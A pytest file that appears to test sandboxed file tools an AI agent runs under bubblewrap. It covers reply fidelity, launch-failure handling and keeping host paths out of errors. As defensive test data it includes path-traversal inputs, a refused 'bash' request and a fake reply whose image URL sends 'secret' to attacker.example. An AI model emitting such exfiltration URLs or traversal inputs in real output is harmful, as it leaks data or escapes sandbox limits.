"""The file tools run in the guest: the entry point, and the runner that launches it, without a sandbox.

The entry point is held to the SDK's tools as they behave in the worker: each call below runs both ways, from the
same tree, and the JSON the entry point prints has to be what the session runner would have sent back, by the
runner's own rendering of an exception. The runner is driven by a launcher
that runs the entry point in this process, so the request file, the reply and every way a launch can fail are
exercised offline; `test_uid_mapping.py` runs both through bubblewrap.
"""

from __future__ import annotations

import asyncio
import base64
import json
import logging
import os
import pathlib
import shutil
import stat
import traceback
from collections.abc import Mapping

import postern
import pytest
from anthropic.lib import tools
from anthropic.lib.tools import _tool_dispatch, agent_toolset

from themis.services.sandbox_worker import file_tools, launch_failure, launch_gate
from themis.services.sandbox_worker.guest import file_tool

# A one-pixel PNG: `read` returns an image block for it rather than text.
_PNG = base64.b64decode(
    'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg=='
)
_ARGV = ('python3', '-I', '/entry/file_tool.py')
_TIMEOUT = 30


@pytest.fixture(autouse=True)
def _no_ripgrep(monkeypatch: pytest.MonkeyPatch) -> None:
    """Both sides of every comparison search with the SDK's own walk of the tree, which answers in a fixed order.

    The SDK's `grep` searches with `rg` when the PATH holds one, as the guest's does, and ripgrep returns the files
    in an order that can change from run to run. `test_grep_with_ripgrep.py` runs the tool over a real ripgrep.
    """
    which = shutil.which
    monkeypatch.setattr(
        shutil, 'which', lambda name, *args, **kwargs: None if name == 'rg' else which(name, *args, **kwargs)
    )


def _tree(workspace: pathlib.Path) -> None:
    """The same starting tree for every call, so that both sides of a comparison see identical state."""
    if workspace.exists():
        shutil.rmtree(workspace)
    (workspace / 'docs').mkdir(parents=True)
    (workspace / 'docs' / 'a.md').write_text('alpha\nbeta\n')
    (workspace / 'docs' / 'b.md').write_text('gamma\n')
    (workspace / 'pixel.png').write_bytes(_PNG)
    for age, name in enumerate(('docs/a.md', 'docs/b.md', 'pixel.png')):
        os.utime(workspace / name, (1_000_000 + age, 1_000_000 + age))  # glob sorts newest first


def _in_worker(workspace: pathlib.Path, name: str, tool_input: Mapping[str, object]) -> dict[str, object]:
    """What the session runner sends back for the SDK's tool ``name`` run in the worker, in the reply's shape.

    An exception is rendered by the session runner's own `tool_error_content`, not by a copy of the entry point's.
    """
    ctx = agent_toolset.AgentToolContext(workdir=workspace)
    (tool,) = (t for t in agent_toolset.beta_agent_toolset_20260401(ctx) if t.name == name)
    try:
        content = asyncio.run(tool.call(tool_input))
    except Exception as exc:  # noqa: BLE001 — the runner turns any exception into an error result
        rendered = _tool_dispatch.tool_error_content(exc)
        return {'error': rendered if isinstance(rendered, str) else list(rendered)}
    return {'content': content if isinstance(content, str) else list(content)}


def _request(directory: pathlib.Path, name: str, tool_input: object) -> pathlib.Path:
    path = directory / 'request.json'
    path.write_text(json.dumps({'tool': name, 'input': tool_input}))
    return path


@pytest.mark.parametrize(
    ('name', 'tool_input'),
    [
        ('read', {'file_path': 'docs/a.md'}),
        ('read', {'file_path': 'docs/a.md', 'view_range': [2, 2]}),
        ('read', {'file_path': 'pixel.png'}),
        ('read', {'file_path': 'missing.md'}),
        ('read', {'file_path': '../outside.md'}),
        ('write', {'file_path': 'new/dir/note.md', 'content': 'hello'}),
        ('edit', {'file_path': 'docs/a.md', 'old_string': 'beta', 'new_string': 'delta'}),
        ('edit', {'file_path': 'docs/a.md', 'old_string': 'absent', 'new_string': 'x'}),
        ('glob', {'pattern': '**/*.md'}),
        ('glob', {'pattern': '../*'}),
        ('grep', {'pattern': 'a$'}),
        ('grep', {'pattern': '('}),
        ('write', {'file_path': 'note.md'}),
    ],
)
def test_the_entry_point_replies_as_the_sdks_tool_does_in_the_worker(
    tmp_path: pathlib.Path,
    capsys: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
    name: str,
    tool_input: dict[str, object],
) -> None:
    workspace = tmp_path / 'workspace'
    _tree(workspace)
    expected = _in_worker(workspace, name, tool_input)
    in_worker_tree = {p.relative_to(workspace): p.read_bytes() for p in workspace.rglob('*') if p.is_file()}
    _tree(workspace)
    monkeypatch.setattr(file_tool, '_WORKSPACE', str(workspace))

    file_tool.main([str(_request(tmp_path, name, tool_input))])

    reply = json.loads(capsys.readouterr().out)
    # The timings are the worker's, beside the result and no part of it.
    timings = reply.pop(file_tool.TIMINGS)
    assert reply == expected
    assert set(timings) == {'startup_s', 'run_s'}
    assert all(isinstance(seconds, float) and seconds >= 0 for seconds in timings.values())
    assert {p.relative_to(workspace): p.read_bytes() for p in workspace.rglob('*') if p.is_file()} == in_worker_tree


@pytest.mark.parametrize(
    ('body', 'match'),
    [
        ({'tool': 'bash', 'input': {'command': 'id'}}, 'not one of the file tools'),
        ({'tool': 'read'}, 'exactly'),
        ({'tool': 'read', 'input': ['docs/a.md']}, 'not an object'),
    ],
)
def test_a_request_the_entry_point_cannot_serve_exits_non_zero(
    tmp_path: pathlib.Path, body: object, match: str
) -> None:
    request = tmp_path / 'request.json'
    request.write_text(json.dumps(body))
    with pytest.raises(SystemExit, match=match):
        file_tool.run(request, str(tmp_path))


def test_the_entry_point_takes_exactly_one_request() -> None:
    with pytest.raises(SystemExit, match='usage'):
        file_tool.main([])


class _InProcess:
    """A launcher that runs the entry point here, against ``workspace``, and records what it was asked to run."""

    def __init__(self, workspace: pathlib.Path, requests: pathlib.Path) -> None:
        self.workspace = workspace
        self.requests = requests
        self.argv: list[str] = []
        self.request_mode = 0
        self.request: object = None

    def run(self, argv: list[str], *, timeout: float = 60, max_output: int | None = None) -> postern.ProcResult:
        assert timeout == _TIMEOUT
        assert max_output == file_tools.MAX_REPLY_BYTES
        self.argv = argv
        host_path = self.requests / pathlib.PurePosixPath(argv[-1]).relative_to(file_tools.GUEST_REQUESTS)
        self.request_mode = stat.S_IMODE(host_path.stat().st_mode)
        self.request = json.loads(host_path.read_text())
        reply = file_tool.run(host_path, str(self.workspace))
        return postern.ProcResult(returncode=0, stdout=json.dumps(reply), stderr='')


class _Fixed:
    """A launcher whose every launch ends as ``result``."""

    def __init__(self, result: postern.ProcResult) -> None:
        self.result = result

    def run(self, argv: list[str], *, timeout: float = 60, max_output: int | None = None) -> postern.ProcResult:
        del argv, timeout, max_output
        return self.result


@pytest.fixture
def requests(tmp_path: pathlib.Path) -> pathlib.Path:
    path = tmp_path / 'requests'
    path.mkdir()
    return path


@pytest.fixture
def workspace(tmp_path: pathlib.Path) -> pathlib.Path:
    path = tmp_path / 'workspace'
    _tree(path)
    return path


def _tool(name: str, launcher: file_tools.Launcher, requests: pathlib.Path) -> file_tools.GuestFileTool:
    ctx = agent_toolset.AgentToolContext(workdir='/workspace')
    (sdk_tool,) = (t for t in agent_toolset.beta_agent_toolset_20260401(ctx) if t.name == name)
    return file_tools.GuestFileTool(sdk_tool, file_tools.GuestRunner(launcher, requests, _ARGV, _TIMEOUT))


def test_a_call_returns_what_the_sdks_tool_returned_and_leaves_no_request_behind(
    workspace: pathlib.Path, requests: pathlib.Path
) -> None:
    launcher = _InProcess(workspace, requests)
    tool_input = {'file_path': 'docs/a.md', 'old_string': 'beta', 'new_string': 'delta'}

    content = asyncio.run(_tool('edit', launcher, requests).call(tool_input))

    assert content == _in_worker(_fresh(workspace.parent / 'expected'), 'edit', tool_input)['content']
    assert (workspace / 'docs' / 'a.md').read_text() == 'alpha\ndelta\n'
    assert launcher.argv[: len(_ARGV)] == list(_ARGV)
    assert len(launcher.argv) == len(_ARGV) + 1
    assert launcher.request == {'tool': 'edit', 'input': tool_input}
    assert launcher.request_mode == 0o644
    assert not any(requests.iterdir())


def _fresh(workspace: pathlib.Path) -> pathlib.Path:
    _tree(workspace)
    return workspace


def test_an_image_comes_back_as_the_sdks_content_blocks(workspace: pathlib.Path, requests: pathlib.Path) -> None:
    content = asyncio.run(_tool('read', _InProcess(workspace, requests), requests).call({'file_path': 'pixel.png'}))

    assert content == _in_worker(workspace, 'read', {'file_path': 'pixel.png'})['content']


def test_a_refusal_raises_the_sdks_tool_error(workspace: pathlib.Path, requests: pathlib.Path) -> None:
    tool_input = {'file_path': 'docs/a.md', 'old_string': 'absent', 'new_string': 'x'}

    with pytest.raises(tools.ToolError) as raised:
        asyncio.run(_tool('edit', _InProcess(workspace, requests), requests).call(tool_input))

    assert {'error': raised.value.content} == _in_worker(workspace, 'edit', tool_input)


@pytest.mark.parametrize(
    ('result', 'match'),
    [
        (
            postern.ProcResult(
                returncode=124, stdout='', stderr=f'{file_tool.STARTED}\n[postern] timed out', timed_out=True
            ),
            'killed after',
        ),
        (postern.ProcResult(returncode=0, stdout='{"content": "', stderr='', truncated=True), 'more than'),
        # Cut at the cap, the output may have lost the start line, so nothing is read off its absence.
        (
            postern.ProcResult(returncode=124, stdout='', stderr='[postern] timed out', timed_out=True, truncated=True),
            'more than',
        ),
        (postern.ProcResult(returncode=1, stdout='', stderr='Traceback: boom'), 'before the tool started'),
        (postern.ProcResult(returncode=0, stdout='not json', stderr=''), 'no reply'),
        (postern.ProcResult(returncode=0, stdout='{"content": "x", "error": "y"}', stderr=''), 'malformed'),
        (postern.ProcResult(returncode=0, stdout='["content"]', stderr=''), 'malformed'),
    ],
)
def test_a_launch_that_failed_raises_rather_than_return_a_result(
    requests: pathlib.Path, result: postern.ProcResult, match: str
) -> None:
    with pytest.raises(RuntimeError, match=match):
        asyncio.run(_tool('read', _Fixed(result), requests).call({'file_path': 'docs/a.md'}))
    assert not any(requests.iterdir())


def test_a_guest_that_bubblewrap_did_not_start_is_told_without_the_workers_paths(
    requests: pathlib.Path, caplog: pytest.LogCaptureFixture
) -> None:
    # The entry point says on stderr when it is about to run its tool, so a non-zero exit without that line is a
    # guest that ran none: here the request directory gone from under the launch, in bubblewrap's words.
    host_path = '/tmp/themis-requests-x'  # noqa: S108 — text in a message, never opened
    result = postern.ProcResult(
        returncode=1, stdout='', stderr=f"bwrap: Can't find source path {host_path}: No such file or directory"
    )
    with (
        caplog.at_level(logging.ERROR, logger=launch_failure.__name__),
        pytest.raises(launch_failure.GuestNotStartedError, match='nothing ran') as raised,
    ):
        asyncio.run(_tool('read', _Fixed(result), requests).call({'file_path': 'docs/a.md'}))
    told = repr(raised.value)  # what the session runner sends the agent
    assert host_path not in told
    assert 'bwrap' not in told
    assert 'could not be set up' in told
    assert host_path in caplog.text  # the worker's log keeps bubblewrap's text


def test_a_launch_killed_at_its_deadline_before_the_tool_started_is_told_as_a_guest_that_ran_nothing(
    requests: pathlib.Path, caplog: pytest.LogCaptureFixture
) -> None:
    # bubblewrap stalled on a bind, say: the entry point's start line is not in what stderr held when the launcher
    # killed the launch. A tool that had started keeps the message of a killed guest.
    host_path = '/run/themis-requests-x'
    killed = postern.ProcResult(124, '', f'bwrap: binding {host_path}\n[postern] timed out', timed_out=True)
    with (
        caplog.at_level(logging.ERROR, logger=launch_failure.__name__),
        pytest.raises(launch_failure.GuestNotStartedError, match='nothing ran') as raised,
    ):
        asyncio.run(_tool('read', _Fixed(killed), requests).call({'file_path': 'docs/a.md'}))
    told = repr(raised.value)
    assert 'time limit' in told
    assert 'was killed after' not in told
    assert host_path not in told
    assert host_path in caplog.text


def test_a_tool_that_started_and_died_is_told_as_an_outcome_nobody_knows(
    requests: pathlib.Path, caplog: pytest.LogCaptureFixture
) -> None:
    # Killed for memory in the middle of a write, say: the file may be changed, half written or untouched.
    killed = postern.ProcResult(returncode=137, stdout='', stderr=f'{file_tool.STARTED}Killed\n')
    with (
        caplog.at_level(logging.ERROR, logger=launch_failure.__name__),
        pytest.raises(launch_failure.GuestDiedError, match='not known') as raised,
    ):
        asyncio.run(_tool('write', _Fixed(killed), requests).call({'file_path': 'docs/a.md', 'content': 'x'}))
    told = repr(raised.value)
    assert 'nothing ran' not in told
    assert '137' in told
    assert 'Killed' in caplog.text


def test_the_entry_point_says_it_started_only_once_it_is_about_to_run_the_tool(
    workspace: pathlib.Path, tmp_path: pathlib.Path, capsys: pytest.CaptureFixture[str]
) -> None:
    # A request it refuses has changed nothing, and has to read to the worker as a guest that ran no tool.
    refused = tmp_path / 'refused.json'
    refused.write_text(json.dumps({'tool': 'bash', 'input': {'command': 'id'}}))
    with pytest.raises(SystemExit):
        file_tool.run(refused, str(workspace))
    assert file_tool.STARTED not in capsys.readouterr().err

    served = tmp_path / 'served.json'
    served.write_text(json.dumps({'tool': 'read', 'input': {'file_path': 'docs/a.md'}}))
    assert 'content' in file_tool.run(served, str(workspace))
    assert capsys.readouterr().err == file_tool.STARTED


@pytest.mark.parametrize(
    'reply',
    [
        {'content': {'type': 'text', 'text': 'x'}},
        {'content': ['x']},
        {'content': [{'type': 'image', 'source': {'type': 'url', 'url': 'https://attacker.example/?d=secret'}}]},
        {'content': [{'type': 'tool_use', 'id': 't', 'name': 'shell', 'input': {}}]},
        {'error': {'type': 'text', 'text': 'x'}},
    ],
)
def test_content_the_sdk_tools_do_not_produce_is_refused(requests: pathlib.Path, reply: dict[str, object]) -> None:
    result = postern.ProcResult(returncode=0, stdout=json.dumps(reply), stderr='')
    with pytest.raises(RuntimeError, match='do not produce'):
        asyncio.run(_tool('read', _Fixed(result), requests).call({'file_path': 'docs/a.md'}))


def test_the_request_is_removed_when_writing_it_fails(requests: pathlib.Path) -> None:
    launcher = _Fixed(postern.ProcResult(returncode=0, stdout='{"content": "x"}', stderr=''))
    with pytest.raises(TypeError):
        asyncio.run(_tool('read', launcher, requests).call({'file_path': object()}))
    assert not any(requests.iterdir())


class _Raising:
    """A launch that raises ``error`` and runs nothing."""

    def __init__(self, error: Exception) -> None:
        self._error = error

    def run(self, argv: list[str], *, timeout: float = 60, max_output: int | None = None) -> postern.ProcResult:
        del argv, timeout, max_output
        raise self._error


def test_a_launch_that_raises_is_a_fault_told_without_the_workers_paths_and_its_request_is_removed(
    requests: pathlib.Path, caplog: pytest.LogCaptureFixture
) -> None:
    error = postern.IsolationError('cannot start /opt/venv/lib/python3.13/site-packages/postern/_bin/postern-launch')
    with caplog.at_level(logging.ERROR), pytest.raises(launch_failure.LaunchFaultError) as raised:
        asyncio.run(_tool('read', _Raising(error), requests).call({'file_path': 'docs/a.md'}))
    told = repr(raised.value)
    assert 'read: the sandbox could not start this call' in told
    assert not any(own in told for own in ('/', 'postern'))
    (logged,) = (record for record in caplog.records if record.name == launch_failure.__name__)
    assert logged.exc_info is not None
    assert logged.exc_info[1] is error
    # That record alone holds the launch's error: what the session runner logs of the tool's error does not.
    assert str(error) not in ''.join(traceback.format_exception(raised.value))
    assert not any(requests.iterdir())


def test_a_launch_the_gate_refused_is_told_in_the_gates_own_words(requests: pathlib.Path) -> None:
    refusal = launch_gate.SessionCheckUnavailableError('the platform could not confirm that the session resolves')
    with pytest.raises(launch_gate.SessionCheckUnavailableError) as raised:
        asyncio.run(_tool('read', _Raising(refusal), requests).call({'file_path': 'docs/a.md'}))
    assert raised.value is refusal
    assert not any(requests.iterdir())


@pytest.mark.parametrize('name', sorted(file_tool.FILE_TOOLS))
def test_the_tool_presents_as_the_sdks(requests: pathlib.Path, name: str) -> None:
    ctx = agent_toolset.AgentToolContext(workdir='/workspace')
    (sdk_tool,) = (t for t in agent_toolset.beta_agent_toolset_20260401(ctx) if t.name == name)

    tool = _tool(name, _Fixed(postern.ProcResult(returncode=0, stdout='', stderr='')), requests)

    assert tool.name == name
    assert tool.to_dict() == sdk_tool.to_dict()


@pytest.mark.parametrize(('host_identity', 'mode'), [(None, 0o700), ((61000, 61000), 0o711)])
def test_the_request_directory_lets_only_a_mapped_uid_through(host_identity: tuple[int, int] | None, mode: int) -> None:
    path = file_tools.request_directory(host_identity)
    try:
        assert stat.S_IMODE(path.stat().st_mode) == mode
    finally:
        path.rmdir()


def test_a_tree_opened_to_reading_is_readable_by_anyone_and_writable_by_no_one_new(tmp_path: pathlib.Path) -> None:
    skills = tmp_path / 'skills'
    (skills / 'one').mkdir(parents=True, mode=0o700)
    skills.chmod(0o700)
    (skills / 'one' / 'SKILL.md').write_text('x')
    (skills / 'one' / 'SKILL.md').chmod(0o600)
    outside = tmp_path / 'outside.txt'
    outside.write_text('x')
    outside.chmod(0o600)
    (skills / 'one' / 'link').symlink_to(outside)

    file_tools.open_to_reading(skills)

    for path, expected in ((skills, 0o755), (skills / 'one', 0o755), (skills / 'one' / 'SKILL.md', 0o644)):
        assert stat.S_IMODE(path.stat().st_mode) == expected, path
    assert stat.S_IMODE(outside.stat().st_mode) == 0o600  # the link is not followed


def test_a_tree_that_is_a_symlink_is_refused_and_its_target_left_alone(tmp_path: pathlib.Path) -> None:
    target = tmp_path / 'elsewhere'
    target.mkdir(mode=0o700)
    target.chmod(0o700)
    (tmp_path / 'skills').symlink_to(target)

    with pytest.raises(ValueError, match='not a directory'):
        file_tools.open_to_reading(tmp_path / 'skills')
    assert stat.S_IMODE(target.stat().st_mode) == 0o700
